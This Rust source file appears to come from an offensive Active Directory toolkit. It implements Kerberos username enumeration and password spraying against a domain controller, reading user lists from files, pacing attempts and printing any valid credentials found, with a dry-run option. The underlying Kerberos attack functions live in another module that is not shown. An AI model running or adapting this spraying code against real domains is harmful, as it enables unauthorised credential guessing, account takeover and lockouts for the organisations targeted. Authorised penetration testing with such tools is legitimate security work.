use super::*;

pub(super) async fn run_user_enum(
    dc: &str,
    kerberos_port: u16,
    domain: &str,
    path: &str,
    out: &Output,
) {
    let content = match std::fs::read_to_string(path) {
        Ok(c) => c,
        Err(e) => {
            out.err(&format!("Cannot read --enum-users file '{}': {}", path, e));
            return;
        }
    };

    let usernames: Vec<&str> = content
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect();

    if usernames.is_empty() {
        out.warn("--enum-users file is empty");
        return;
    }

    out.section(&format!("Username Enumeration ({} names)", usernames.len()));

    let results = crate::kerberos::enumerate_users(dc, kerberos_port, domain, &usernames).await;

    let valid: Vec<_> = results.iter().filter(|r| r.exists).collect();
    let invalid: Vec<_> = results.iter().filter(|r| !r.exists).collect();

    for r in &valid {
        out.ok(&format!("[VALID]   {} ({})", r.username, r.note));
    }
    for r in &invalid {
        out.info(&format!("[invalid] {} ({})", r.username, r.note));
    }

    out.ok(&format!(
        "User enum done: {}/{} valid usernames found",
        valid.len(),
        results.len()
    ));
}

pub(super) async fn run_spray(
    dc: &str,
    krb_port: u16,
    domain: &str,
    path: &str,
    password: &str,
    delay_secs: u64,
    dry_run: bool,
    out: &Output,
) {
    let content = match std::fs::read_to_string(path) {
        Ok(c) => c,
        Err(e) => {
            out.err(&format!("Cannot read --spray-users file '{}': {}", path, e));
            return;
        }
    };

    let usernames: Vec<String> = content
        .lines()
        .map(|l| l.trim().to_string())
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect();

    if usernames.is_empty() {
        out.warn("--spray-users file is empty");
        return;
    }

    out.section(&format!(
        "Password Spray ({} users, Kerberos preauth)",
        usernames.len()
    ));
    out.warn(&format!(
        "Target: {} - Password: [REDACTED] - Delay: {}s",
        domain, delay_secs
    ));

    if dry_run {
        out.info(&format!(
            "[DRY RUN] Would spray {} users - not sending any requests",
            usernames.len()
        ));
        for u in &usernames {
            out.finding("  would spray:", u);
        }
        return;
    }

    out.warn("Spraying - monitor lockout counter via LDAP to avoid account lockouts");

    let delay_ms = if delay_secs > 0 {
        delay_secs * 1000
    } else {
        200
    }; // default 200ms
    let results =
        crate::kerberos::spray_kerberos(dc, krb_port, domain, &usernames, password, delay_ms).await;

    let success: Vec<_> = results.iter().filter(|r| r.success).collect();
    let disabled: Vec<_> = results
        .iter()
        .filter(|r| r.note.contains("disabled") || r.note.contains("locked"))
        .collect();

    if success.is_empty() {
        out.info("Spray: no valid credentials found");
    } else {
        out.critical(&format!(
            "Spray: {} valid credential(s) found!",
            success.len()
        ));
        for r in &success {
            out.critical(&format!(
                "  [VALID] {}:{} - {}",
                r.username, "[password]", r.note
            ));
        }
    }

    if !disabled.is_empty() {
        out.warn(&format!(
            "Spray: {} disabled/locked account(s) skipped",
            disabled.len()
        ));
    }

    out.ok(&format!(
        "Spray complete: {}/{} valid, {} errors",
        success.len(),
        usernames.len(),
        results.iter().filter(|r| r.note.contains("error")).count()
    ));
}
